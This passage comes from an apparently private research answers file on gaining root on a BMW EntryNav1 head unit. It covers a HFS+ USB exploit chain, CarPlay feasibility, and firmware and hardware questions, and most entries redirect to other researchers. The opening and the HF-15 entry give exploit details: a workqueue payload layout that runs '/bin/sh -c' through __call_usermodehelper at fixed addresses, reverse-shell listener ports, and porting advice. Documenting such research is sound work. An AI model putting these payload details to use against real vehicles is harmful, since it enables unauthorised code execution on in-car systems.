`6c4d99ddf1c6910360703871becfcdfcf5befb6c9c4974f37322d7a114eaefb9` (raw 8 MiB) and `6178b241ee45fde8a25af69dbc02c3ba139ef50b1c84df654da863f12c2018b7` (USB MBR 9 MiB) — these are the inputs the builders hash-check, not the older `5eee77…`/`4084c685…` pair printed in the 25/12 fallback report; (d) the v3/v5/v8 images and v9 offline candidate with the hashes in HF-15 (v9 USB `2cbd7da4b4215816feeabe135ef1afa9430fe0302d50a4fbb64a4e0c8670c167`, v8 USB `03af5960c105de8a82485ba70a6715984519099168ac572cdc6b05d961aed37e`); (e) kernel/address material: `vmlinux.elf` (`55a6c52abb9176cedd0b638cf5dde736082d5ad29247cdcfe21e8f8655ce9e08`), the installed 008 `hfsplus.ko` (`file_00486.bin`, `0d74d67fde5052124c25e8ab701314a2c5338eab6903de6abeda83b63f36b2c8`) and the lab reference module (`f5eab53438769928eeea0c177a067b5944320a991c7ae8a3e017fe992c44ad71`), `main_kernel.config` (`1d31e32440f8bab7c592cd64a48d85e7605a07370512f13eadf20d442cf59de1`), and the ROP note with all addresses in HF-02; (f) workqueue payload layout: `schedule_work(M)` with `work.func=__call_usermodehelper`, `wait=UMH_WAIT_EXEC`, a 256-byte fake `subprocess_info` at M=`0x8056e574`, completion at M+240, `argv[0]="/bin/sh"`, `argv[1]="-c"`, `argv[2]`=script; (g) validators and harness: `unicorn_workqueue_v9_fullpath.py` (`55b71c3bfc999fcf833cdc5ec751763df57717c6267f5b9abd2ac90737e97d3f`), `unicorn_workqueue_v9_helper_unit.py` (`11648ae209b5dc8747df42073dc1fc49a58b8d5b304870de0e03f9f34792b62d`), `test_v9_nodevnull.sh` (`0355e23973ae3000cb918b57f934218f775766aa182b998a4bfb577b83eaeda2`), `reverse_shell_server.py`, `v8_3806_monitor.py` (diagnostics capture, listener, command loop) and the evidence logs. The v8 writer launcher was `logs/run_write_usb_probe_workqueue_v8_2026-12-28.ps1` (`6460e4d47bef4fdeafae243b58724052fbdc266b3407c07cba0cfd02d8aacda9`) run elevated, with the USB SHA verified; no v9 USB was written by me. Dependencies/commands: builders are Python 3 stdlib scripts (run with Python 3.12 on Windows) invoked as `python tools/build_workqueue_v9_probe.py`; the builders assert the saved base image hashes and write the raw/USB pair; offline validation uses Python 3 + Unicorn 2.1.4 under WSL/Linux (`python3 tools/unicorn_workqueue_v9_fullpath.py`, `python3 tools/unicorn_workqueue_v9_helper_unit.py`) plus `bash tools/test_v9_nodevnull.sh` with qemu-arm-static and the real 008 BusyBox/chroot; USB writing needs elevated PowerShell and the stick. What is withheld: credentials, keys, VIN/serials/personal data; final sharing of proprietary firmware and full raw logs is subject to the owner's approval. Nothing in the withheld set is a working shell; no such shell exists in the record.
Evidence / files: `experiments/umh_bypass_sshd_2026-12-27/evidence/*build_meta.json`; `evidence/unicorn_workqueue_v9_*.txt`; `evidence/v9_nodevnull_test.txt`; `evidence/write_usb_log_workqueue_v8.txt`; master report and ROP report hashes in HF-01.
Unit / firmware / date tested: 08 car for v3/v5/v8; v9 offline only; 2026-12-27/28.
Test status: car tested (v3/v5 helper proof; v8 negative); bench tested offline (v8/v9); v9 field not tested.
Confidence: high that no complete remote-shell package exists; high for the listed hashes; medium/high that the bundle rebuilds the field images exactly (hash guards enforce the saved inputs).

### HF-15 [P0][08]
Answer: (a) Root-helper proof: v3 and v5. v3 was the workqueue sentinel build (background listeners on 65200/3490, foreground 90-s sleep and SysRq write; restart 17:24:30.803). v5 was the workqueue timeout build (foreground `timeout -t 60 nc -ll -p65200` plus marker; restart 18:04:17). Both share the same compact base/ROP/workqueue builder family, but they are different scripts/builders. (b) The failed/unresolved delivery variants are v4 (foreground 65200/3490, no marker), v6 (reverse 81, restart likely from marker but no direct log), v7 (dual 81/8888; no connection and no restart; white screen was HBMost), v8 (reverse 81 + fallback 3806; no connection/restart; trigger/helper unresolved) and, historically, v1/v2 (background jobs, no reliable root proof; v1's 16:43:09 restart is not attributable). v3/v5 were not built from the same script as v4-v7; each version has its own `build_workqueue_*` script consuming the same compact chain (list in HF-14). The "working USB-pendrive exploit" is therefore the HFS+→ROP→workqueue→root-helper chain, with v3/v5 as its hardware proof; there is no version that yields a remote shell. The delivery channel remains broken in all of: listener binding/reachability, port/firewall selection, Windows profile, `/dev/null`/background stdin, trigger reliability, and SSH (never reached). R2/persistence were never executed. For 26, port the HFS+ builder/ROP/workqueue design with 026-specific symbols, not the 008 addresses; use a delivery design without background jobs or blocked ports and keep a non-rebooting test like v8. Do not represent v7 or the older reports as a working shell. Hash table (raw/USB): v1 `63b10ca5de6457db6f01e0a8b47b09342ab8df335d32d87baae3188757c656db` / `8a316777508ad343f4cb05bce79e874da73bb5426869bb0d80397298799546cc`; v2 `9c8ad63578499cfb32a46d1da4fec5053875457afaabfa9b600c14ac11f2620f` / `2fb9e4947195eba20e9f860d951c3c05b5b48f1de49bb897149ed8c2053c7ed6`; v3 `bf0ed535b369d8c6c71555e7620243e34b142d4371630c82953a87b238a4d6d7` / `c221381709a1eb59c963f8f85ff158b6a6126fab5fe74657c5c0d2b23a073a4f`; v4 `afd71054e2709f11be64b91e821272231efb7016b3573c132b23d709d7ca88f6` / `87f1a6f17ea732161aa6de66204f419980fbf94384b2987a1b6338b1f24a29be`; v5 `4fbfba18822f89122d4f680f8abd591ddc7cb1321c1ede1007bb2fc1487bec0e` / `d4891a640a9f4b046b2fcad8275cdc3cd4feb3f167a0cc89e4f10d5225941eb0`; v6 `9a366a4e043b51da73eb74a7b403dbf5b7594eef340b8b697afa207957e23629` / `d5ce80c79860daff5025818a173c7bd7d4425efaebc8ce723c119bd322ae542d`; v7 `8f97ff193f2f67bf7148ee58f1066d86d1436c98ceca575afd2f77006d499632` / `27315dc684e404b34964194c42395c9e52c03ce86ae8e5de6f4cfea311121854`; v8 `67077435328ad91847a962ecb26e843c8f8ef1d4c65c072884c311097f309c88` / `03af5960c105de8a82485ba70a6715984519099168ac572cdc6b05d961aed37e`; v9 `477f9dccecf526f0a0fe8a0eb42078fe0518aff7b118c01c3cdb8d8793458999` / `2cbd7da4b4215816feeabe135ef1afa9430fe0302d50a4fbb64a4e0c8670c167`.
Evidence / files: `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` §4.4/§8.3 and §8.5 (v1-v7); `evidence/workqueue_v8_reverse81_listen3806_build_meta.json`; `evidence/workqueue_v9_busybox_reverse81_8888_sysrq_build_meta.json`; image files in `experiments/umh_bypass_sshd_2026-12-27/poc/`.
Unit / firmware / date tested: 08 car, 130.008.003; v1-v7 2026-12-27, v8 2026-12-28, v9 offline.
Test status: car tested (v1-v8); bench tested offline (v9); v9 field not tested.
Confidence: high.

## 3. 26 kernel, ZV compression and symbols

### KER-01 [P0][ANY]
Answer: Not my unit / no 130.026.001 kernel artifacts on my side: no 026 `vmlinux`, `System.map`, dump, production IKCONFIG, 5,807,812-byte ZV-unpacked image or ZV decoder. I do not know the source of mahmoodali's 5,807,812-byte result beyond that public project. Redirect to the 26 project (owner of the F31 130.026.001) and XanderSDK33 for 26/110.x material.
Evidence / files: none for 130.026.001; our kernels are 130.008.003 only (HF-01).
Unit / firmware / date tested: not applicable; no 026 testing.
Test status: not tested.
Confidence: high.

### KER-02 [P0][ANY]
Answer: No. I have no ZV block-format documentation, decoder or acceptance CRC/SHA implementation; the 5a 56 01 block path was not worked on by me. Redirect to the 26 project/XanderSDK33. I can only offer the 008 kernel files listed in HF-01, not a 026 ZV decoder.
Evidence / files: none for ZV; 008 `vmlinux.elf` and config hashes in HF-01.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### KER-03 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x and 130.026.001 kernels/configs. For the 008 comparison I can share our 008 `vmlinux.elf`, `hfsplus.ko` and `main_kernel.config` with the hashes in HF-01; those are not 110.x/026 material.
Evidence / files: HF-01 list; installed 008 `hfsplus.ko` SHA-256 0d74d67fde5052124c25e8ab701314a2c5338eab6903de6abeda83b63f36b2c8; lab reference `hfsplus.ko` SHA-256 f5eab53438769928eeea0c177a067b5944320a991c7ae8a3e017fe992c44ad71.
Unit / firmware / date tested: not applicable to 110.x; 008 files static only.
Test status: static only.
Confidence: high.

### KER-04 [P1][ANY]
Answer: No 130.026.001 kernel/emulator environment exists on my side. Our Unicorn and chroot harnesses run only the 008 payload/helper and are not a full QEMU production-kernel environment; I can share the harness scripts but not a 026 kernel. Redirect to the 26 project for 026 QEMU/setup notes.
Evidence / files: 008 validators and build images in HF-14/HF-15; no 026 files.
Unit / firmware / date tested: not applicable.
Test status: not tested.
Confidence: high.

### KER-05 [P2][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x versus 130.026.001 config differences. My only kernel config is the 008 130.008.003 `main_kernel.config`; no 110.x diff and no 026 config.
Evidence / files: 008 `main_kernel.config` SHA-256 1d31e32440f8bab7c592cd64a48d85e7605a07370512f13eadf20d442cf59de1.
Unit / firmware / date tested: 008 static only; 110.x/026 not tested.
Test status: not tested.
Confidence: high.

## 4. Debug mode, 110.x measurements, CAFD/coding and F028

### DBG-01 [P0][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x CAFD, TRACE/HUTR at group 3004 / 0x30040B, NCD/coding read and backup hash. I do not have 110.x measurements; our 08 CAFD is 00000DED_003_015_028 and, after the cutoff, I found a real 2026-12-05 E-Sys NCD read from it showing TRACE/HUTR=0x00 (see the addendum). That is not a 110.x measurement and not a fresh live read.
Evidence / files: `docs/15_programming_data_acquisition.md` (008 CAFD); no 110.x measurement files.
Unit / firmware / date tested: 08 static identity only; 110.x not tested.
Test status: static only for 008; 110.x not tested.
Confidence: high.

### DBG-02 [P0][X]
Answer: Not my unit / redirect to XanderSDK33 for the 110.x CAFD `00000DED_003_015_007` parameter enumeration and hidden `System_Adjustment` analysis. I did not enumerate that CAFD or compare 110.x with 130.x.
Evidence / files: none for CAFD 003.015.007; 008 CAFD is 003.015.028.
Unit / firmware / date tested: 110.x not tested.
Test status: not tested.
Confidence: high.

### DBG-03 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x `debug_mode_manager`, caller comparison and `fw-debug-mode.service` symlink state. I have not done that 110.x binary comparison.
Evidence / files: none for 110.x; our 008 is covered by the 26 owner's static work, not mine.
Unit / firmware / date tested: 110.x not tested.
Test status: not tested.
Confidence: high.

### DBG-04 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 (and the 26 project for 130.026.001) for the Coding `10 41`/Programming `10 02` SecurityAccess `27` seed tests and L5 key question. I did not collect such logs from our 08 and have no seed/L5 data.
Evidence / files: none from this operator.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### DBG-05 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for genuine online ISTA/AOS/workshop attempts and F028 L5 responses. No such test or backend log exists on my side.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### DBG-06 [P1][X][ANY]
Answer: Not my data. I found a real 2026-12-05 E-Sys NCD read from our 130.008.003 (TRACE/HUTR=0x00; see addendum), but cannot confirm alpgucuk's 130.008 dump or the 130.011 U09 TRACE/HUTR/A4A/API_APPLE_AUTH_CHIP_ON_OFF/MIRRORLINK values. I can share our static CAFD container (00000DED/003.015.028), the E-Sys NCD read (with owner approval), and 008 EVFS/AppFS extracts (see DBG-09). Redirect to XanderSDK33/alpgucuk for their live coding values.
Evidence / files: static CAFD identity in `docs/15_programming_data_acquisition.md`; the 2026-12-05 E-Sys NCD read described in the addendum.
Unit / firmware / date tested: 008 car, 130.008.003; NCD read 2026-12-05; other coding values not independently checked.
Test status: car tested (historic E-Sys NCD read 2026-12-05); not re-tested for this addendum.
Confidence: high for the limitation; unknown for the reported values.

### DBG-07 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for any new 110.x shell/SSH/debug access. On our 08 there is no shell, no SSH and no debug access; the best result remains root-helper execution (HF-08). Our blocker is the delivery channel and trigger, not a new persistence method.
Evidence / files: HF-08 evidence; no root/SSH transcript.
Unit / firmware / date tested: 08 field car through 2026-12-28; 110.x not answered.
Test status: car tested (negative for shell on 08); 110.x not tested.
Confidence: high for 08; 110.x redirect.

### DBG-08 [P2][X]
Answer: Not my unit / redirect to XanderSDK33 for the 110.x at-rest and TRACE=01 port scans. Our limited 08 field observations (not a full scan) were: eth0 TCP 3806/3804/22/8888 probes timed out while field rules were active; 8888/usbDLink0 was never tested; I have no full at-rest high-port scan or 110.x comparison.
Evidence / files: `tcp_probe.py` outputs in `experiments/umh_bypass_sshd_2026-12-27/evidence/`; no 110.x scan data.
Unit / firmware / date tested: 08 only; 110.x not tested.
Test status: car tested (limited 08 probes); 110.x not tested.
Confidence: high for the limitation.

### DBG-09 [P1][ANY]
Answer: Yes, partially: for our 130.008.003 I can share privately, with owner approval, the extracted EVFS/AppFS trees, extracted `vmlinux.elf`, the installed and lab-reference `hfsplus.ko` files and `main_kernel.config`, the static CAFD identity (00000DED_003.015.028), and — found after the original cutoff — an original E-Sys NCD read dated 2026-12-05 (`CAFD_00000DED_003_015_028.ncd`, 2,590 bytes, SHA-256 `32ec78e628e4c6dfe578204828b0391b7a12aed6be4812c6326df1d4288de8c4`). The E-Sys log confirms `READ_NCD_FROM_ECU` on `HU_ENTRYNAV_0x63` and generation of that file; its TRACE/HUTR byte at NCD address 0x30040B is 0x00 (plain field). I do not have F028 test logs or a raw eMMC/NAND dump, and this NCD is a 2026-12-05 snapshot, not a fresh read. The underlying firmware is proprietary BMW/Marelli data; any share would be private only. No branch/commit exists (local research store). Hashes for the kernel files are in HF-01.
Evidence / files: `analysis/firmware/psdzdata_4_02_13/extracted/evfs_130_008_003_flat`, `.../appfs_130_008_003_flat`; `experiments/kernel_fs_audit_2026-12-24/evidence/vmlinux.elf`; installed `hfsplus.ko` SHA-256 0d74d67fde5052124c25e8ab701314a2c5338eab6903de6abeda83b63f36b2c8; lab reference `hfsplus.ko` SHA-256 f5eab53438769928eeea0c177a067b5944320a991c7ae8a3e017fe992c44ad71; `main_kernel.config` SHA-256 1d31e32440f8bab7c592cd64a48d85e7605a07370512f13eadf20d442cf59de1; `C:\Data\CAF\CAFD_00000DED_003_015_028.ncd`; `C:\Data\Logs\E-Sys_20261205_215807.log`.
Unit / firmware / date tested: 08 car, 130.008.003; NCD read 2026-12-05; other static artifacts 2026-12-24/28.
Test status: static only for the artifact inventory; the NCD at 0x30040B was read from the car on 2026-12-05, not re-read for this addendum.
Confidence: high for the NCD content/date and TRACE=0x00 on 2026-12-05; no claim that it is still current without a fresh read.

### DBG-10 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x F028 gate, TRACE=hybrid behavior, switch values, callers, firewall and debug-manager conclusions. Our 08 static evidence does not test those 110.x questions.
Evidence / files: none for 110.x; our 008 results are limited to the HFS+ work above.
Unit / firmware / date tested: 110.x not tested.
Test status: not tested.
Confidence: high.

## 5. KISU, SWUP, update and recovery paths

### KISU-01 [P0][X]
Answer: Not my unit / redirect to XanderSDK33 for the full 110.x/130.x update/recovery and `debug_mode_manager`/`fw-*-mode-v4` disassembly he offered. I have no such cross-branch disassembly package to share. Our `fw-field-mode-v4` firewall strings are only used in HF-04 evidence.
Evidence / files: none offered by me beyond the 008 `fw-field-mode-v4` static rule excerpts used in HF-04.
Unit / firmware / date tested: not tested for 110.x.
Test status: not tested.
Confidence: high.

### KISU-02 [P0][X]
Answer: Not my unit / redirect to XanderSDK33 for confirmation of the `kisurecovery` imports, `/usr/bin/timeout -t 120 /bin/sh ` literal, `install_area`/`active_area` construction and trigger units. I did not independently reverse those 110.x/130.x paths.
Evidence / files: none from me.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### KISU-03 [P1][X][ANY]
Answer: I have no independent findings on how `kisurecovery` scans `install_area`/`active_area`, filename/metachar/traversal control, or an earlier parser bug. Not tested by me; the 26 project's static findings are theirs to confirm/refute. Redirect to XanderSDK33 for the primary answer.
Evidence / files: none from me.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high for the absence of my data.

### KISU-04 [P1][X][ANY]
Answer: No independent results on `kisuswagnt`, `SIGNVERIFYOPTION=1`/SHA-1 handling, the "signature bypassed" branch, verification/extraction order or libarchive 2.8.4 XAR/symlink behavior. Not tested by me; redirect to XanderSDK33 / the 26 project.
Evidence / files: none from me.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### KISU-05 [P1][ANY]
Answer: I have not tested any unsigned USB/SWUP path, nor creating `istep_update_requested.log`/`kisu_session.log`, nor a parser bug. I have no 110.x vs 130.x difference data beyond the 26 project's static findings. Not tested by me.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### KISU-06 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for the `earlystarter::Startusbrecovery` trigger, sshd start and firewall/profile behavior. I have not tested it.
Evidence / files: none from me.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### KISU-07 [P2][ANY]
Answer: No KeenLab-style firmware-update/code-signing root or new SWUP/update parser PoC was found or tested by me. I cannot speak for the whole public state beyond my cutoff; no such result exists in the 08 artifact set.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: medium (absence of evidence only within this project).

### KISU-08 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for review and confirmation/refutation of the 26 project's KISU/SWUP findings and 110.x-vs-130.x offset differences. I did not review those binaries.
Evidence / files: none from me.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

## 6. USB-Ethernet, DSI high ports, Speech 48925 and network surface

### NET-01 [P0][X]
Answer: Not my unit / redirect to XanderSDK33. I have no `usbDLink0` live test, no DUB-E100/AX88772B adapter, and no TRACE=01 session. Our limited 08 eth0 probes did not show any DSI high-port or 3804/3806 listener. The adapter/test is not done on my side.
Evidence / files: no usbDLink0/adapter logs; limited eth0 probe outputs in the HFS+ evidence directory.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### NET-02 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for the usbDLink0 test plan, raw DLT captures, adapter USB IDs and power/detection issues. I have not performed the test and have no adapter.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### NET-03 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x `96-ethDLink`/`startNET.sh`/asix behavior and the correct adapter result. I did not test asix or usbDLink0.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### NET-04 [P1][X][ANY]
Answer: No Speech 48925 request, DSI capture or evidence about `HBSpeech.service`/`CHBJobExecutor::execute`/`doExportTCPIP` was produced by me. Not tested; redirect to XanderSDK33 for the primary 110.x answer.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### NET-05 [P1][ANY]
Answer: I did not scan the 13 DSI high ports, so I cannot say whether the numbers are stable across boots/branches or whether another service bound in a live scan. My 08 field probes were limited (3806/3804/22/8888 timeouts); I have no DLT capture. Unknown.
Evidence / files: limited `tcp_probe.py` outputs only; no full scan or DLT.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high for the limitation; unknown for the port behavior.

### NET-06 [P2][ANY]
Answer: I have no new results on the running-HMI 0x1001 heap OOB or the DLT 3490 residual lead; I did not investigate them. To me this remains unsolved/unworked, not confirmed.
Evidence / files: none from me; 26's earlier work is theirs.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: medium (no work done; public status not surveyed).

## 7. cemck, CarPlay HMI, Apple authentication and bench validation

### CP-01 [P0][X]
Answer: Not my unit / redirect to XanderSDK33. I have had no private contact with cemck, no entry point, firmware branch, privilege level, recovery path, PoC or artifact from him, and nothing to relay. I cannot report the four comment-23 answers.
Evidence / files: none; I have not seen content beyond the public issue.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### CP-02 [P0][X]
Answer: Not my unit / redirect to XanderSDK33. I cannot classify cemck's three screenshots as emulator/frontend or real-HU evidence; I have not seen the emulator, frontend code or UI hooks and have no terms to relay.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### CP-03 [P0][X][ANY]
Answer: For our 08: no `EntryCarPlayDW`, no equivalent EntryNav1 CarPlay HMI plugin/source/binary and no interface documentation. What is missing for an iDrive CarPlay menu is the whole integration layer: plugin/UI entry point and menu, show/hide/focus/overlay handling, CarPlay telemetry/input wiring, reverse-camera/PDC priority over CarPlay video and a safe return to the stock UI, plus the underlying stack/auth/USB path. I cannot answer for 110.x or cemck; redirect to XanderSDK33.
Evidence / files: our static CarPlay assessment in `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` Annex A and `analysis_carplay_draft.md`; no plugin file exists in the 008 EVFS/AppFS inventory.
Unit / firmware / date tested: 08 static analysis, 2026-12-27.
Test status: static only.
Confidence: high for the absence on 008; medium for completeness of the absence search; 110.x unknown.

### CP-04 [P0][X][ANY]
Answer: On our 08 I have not probed the I2C bus, photographed or identified an MFi authentication chip, or run `i2cdetect`. The reported `API_APPLE_AUTH_CHIP_ON_OFF=aktiv` is a third-party coding read we have not independently verified; `HasAppleAuth`/variant flags and the Apple media libraries (iAP/iPod) are not evidence of a populated CarPlay-capable MFi chip. Our unit's chip presence, address and usability are unknown. Redirect to XanderSDK33 for 110.x; any physical check should be done on a bench.
Evidence / files: `analysis_carplay_draft.md`; `docs/17_ssh_and_apple_plugin_assessment.md` (media/iAP vs CarPlay distinction); no I2C/chip photo or probe log from our 08.
Unit / firmware / date tested: 08 not tested.
Test status: not tested.
Confidence: high that I did not test it; unknown for chip population.

### CP-05 [P1][X][ANY]
Answer: For our 08 the static picture is the EntryNav1 Tegra2/Linux 3.1.10 design: host-side EHCI controllers and `cdc_ncm`; no standard `g_ncm`/`g_eth`/`gadgetfs` path was found. Public 2015 teardown facts describe USB host-only and no Wi-Fi. I did not test a DUB-E100/AX88772B, role switching, NCM, or an iPhone, so no live path is demonstrated. The EntryNav2 host/usbfs iAP2+NCM approach cannot be assumed to work on EN1; I have no evidence that a gadget/NCM role switch is possible. Redirect to XanderSDK33 for 110.x.
Evidence / files: `analysis_carplay_draft.md`; `docs/104_usb1_usb2_hsd_analysis.md`; `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` A.2; no live adapter/NCM logs.
Unit / firmware / date tested: 08 static only; no live USB CarPlay test.
Test status: static only.
Confidence: medium-high for the static host-only/no-gadget finding; unknown for any unsearched role-switch path.

### CP-06 [P0][X][ANY]
Answer: No CarPlay bench exists on my side. I cannot offer a restorable unit and do not have the required separate display/video path, iDrive bench, 12 V/wake setup, real iPhone/cable or supported USB-Ethernet adapter. The comment-22 testing unit is the better redirect for bench work; redirect to its owner/XanderSDK33.
Evidence / files: no bench inventory; UNIT-04 list.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### CP-07 [P1][X][ANY]
Answer: For our 08 the native/ported CarPlay stack is not present and has not been run: no `en1_carplay` supervisor/service or HMI plugin exists on my side, and there is no CarPlay session evidence. Static blockers to investigate before any real install are: no shipped CarPlay stack/auth; MFi chip presence and I2C use unverified; USB host-only / NCM-or-host-usbfs path unproven; H.264 profile/level and OMX/LayerManager fit; audio and microphone routing; touch/iDrive input; reverse-camera/PDC priority and return to stock UI; and, fundamentally, root is not obtained on our 08. I cannot say which blocker would fail first without a bench. Redirect to XanderSDK33/the 26 project for their stack state.
Evidence / files: `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` Annex A; `analysis_carplay_draft.md`; `docs/17_ssh_and_apple_plugin_assessment.md`; no CarPlay process/session logs.
Unit / firmware / date tested: 08 static analysis; no CarPlay run.
Test status: static only.
Confidence: high for absence on 008; medium for the relative importance of each blocker.

### CP-08 [P1][X][ANY]
Answer: No real EntryNav1 CarPlay or AirPlay session has been demonstrated in our project, and certainly not on our 08; I know of no verified end-to-end public EntryNav1 result as of this cutoff. The public EN1 repositories are offline prototypes/labs. `HBCarPia` is PIA over MOST (profiles/phonebook/radio), not Apple CarPlay; `libBMWiAP`/Apple media libraries are iPod/iAP, not CarPlay. I found no hidden OEM CarPlay plugin in the 008 firmware. Root was not obtained, so a root-only hidden path was not tested. Redirect to XanderSDK33 for 110.x and for the latest public state.
Evidence / files: `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md` Annex A; `docs/17_ssh_and_apple_plugin_assessment.md`; `docs/18_a4a_and_multimedia_pipeline.md`; `HBCarPia`/`libBMWiAP`/`libApple_plugin` inventory entries.
Unit / firmware / date tested: 08 static analysis, 2026-12-27; no CarPlay/AirPlay test.
Test status: static only.
Confidence: high for no demonstration in our project; medium for the global public claim.

### CP-09 [P1][ANY]
Answer: Not my evidence: I have no laptop/QEMU CarPlay setup, no iPhone/iOS test data, no USB cable/display/audio/mic bench and no cemck emulator results. I would accept "CarPlay working" on an EntryNav1 only with a real unit + real iPhone over USB showing a live CarPlay session on the HU display, real audio/mic, iDrive/touch control, stable through a cold-start/ignition cycle, and correct reverse-camera/PDC and stock-UI priority; emulator-only or isolated UI frames would be preliminary evidence, not acceptance. This is a proposed criterion, not tested by me.
Evidence / files: none; acceptance criteria are my engineering proposal.
Unit / firmware / date tested: 08 not tested.
Test status: not tested.
Confidence: medium (proposed criteria); high that no such evidence exists on my side.

### CP-10 [P2][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x (and 130.026.001 if available) kernel/rootfs USB/audio/video/input comparisons. I can share our 130.008.003 `vmlinux.elf`, `main_kernel.config`, `hfsplus.ko` and extracted filesystem inventories with the hashes in HF-01/DBG-09, but not 110.x or 026 material.
Evidence / files: HF-01/DBG-09 hashes; 008 EVFS/AppFS extracts.
Unit / firmware / date tested: 008 static only; 110.x/026 not tested.
Test status: static only.
Confidence: high.

### CP-11 [P1][X][BENCH]
Answer: No: I have no restorable bench and cannot validate a 26-specific HFS+ image, installer payload or CarPlay/HMI build. I also lack the separate display/audio/iDrive bench, iPhone/cable and supported adapter. I will not run such builds on the 08 field car. Redirect to the comment-22 testing-unit owner or another bench operator; prerequisites are in HF-09.
Evidence / files: none; no bench.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### CP-12 [P0][X]
Answer: Not my unit / redirect to XanderSDK33. I have no cemck USB exploit package, screen/entry point, helper/root-stage files, container/on-disk layout or SHA-256 hashes, and no way to classify it as HFS+, update/parser or signed/unsigned SWUP. I cannot provide it.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

## 8. Hardware, UART, card-edge, W25Q32 and RCM

### HW-01 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for Card-edge UART/JTAG/USB0 pinouts, connector/board photos, voltage/level measurements or the VCM/Main Board test-point map. I have not done those measurements on our 08 beyond identification photos.
Evidence / files: none for 110.x; our label/PCB photos are only identification evidence (see HW-05).
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### HW-02 [P1][X]
Answer: Not my unit / redirect to XanderSDK33 for the 110.x board-harness "Debug UART" MCU-vs-Tegra finding, baseboard test points and VCM card-edge access. I did not measure UART on our 08 and have no exception/success to report.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### HW-03 [P2][X]
Answer: Not my unit / redirect to XanderSDK33 for 110.x W25Q32/BCT, eMMC and NAND access, dumps and mapping. I have no chip-level dumps from the 08 car (one eMMC/NAND or W25Q32 dump is not available), and no reader access.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### HW-04 [P2][X]
Answer: Not my unit / redirect to XanderSDK33 for the 110.x RCM/APX PID, T20/T30 finding, Fusee Gelee applicability and attempts. I did not run RCM/Fusee Gelee tests.
Evidence / files: none.
Unit / firmware / date tested: not tested.
Test status: not tested.
Confidence: high.

### HW-05 [P2][X][08]
Answer: For our 08 I have no VCM 900-60852 / Yamaichi AK 22 15366 FF connector pinout, service-manual pages, measured 307 kHz link or board-revision measurements. I have only identification photos of the unit label and PCB; no VCM connector pinout data. Redirect to XanderSDK33 for 110.x VCM details. Any photos would be shared privately and sanitized with owner approval.
Evidence / files: label transcription/A19 correction under `hardware/labels/`; PCB identification photos (not a pinout/test-point map); no 307 kHz measurement log.
Unit / firmware / date tested: 08 visual identification only; no electronic measurement.
Test status: not tested.
Confidence: high.

### HW-06 [P1][08][BENCH]
Answer: Our 08 was removed/opened only for label/PCB photos; it has no chip reader, card-edge access, UART, soldering or test probes. No physical recovery method was tested beyond USB removal and HU power cycling; there is no backup/dump with a hashed file. It is a street car, not a bench. For the comment-22 bench, redirect to its owner.
Evidence / files: `hardware/hardware_notes.md`; `hardware/labels/2026-12-05_transcription.json`; no NAND/eMMC/UART/card-edge logs or backups.
Unit / firmware / date tested: 08 field car; physical access limited to photos; no recovery bench test.
Test status: not tested (no hardware recovery path); car observed for power-cycle recovery.
Confidence: high.

## 9. Coordination, sharing and follow-up

### CO-01 [P1][ANY]
Answer: Yes: this is the single answers file with all 72 IDs. Preferred channel: the same private channel through which these questions arrived; no public issue reply/post. I have no objection to sharing this file with another owner's AI for research, provided the 08 owner approves, it remains private and VIN/serials/credentials are stripped. I cannot speak for the 26 side or cemck.
Evidence / files: this file; no public reply posted.
Unit / firmware / date tested: not a technical test.
Test status: not tested.
Confidence: high.

### CO-02 [P1][ANY]
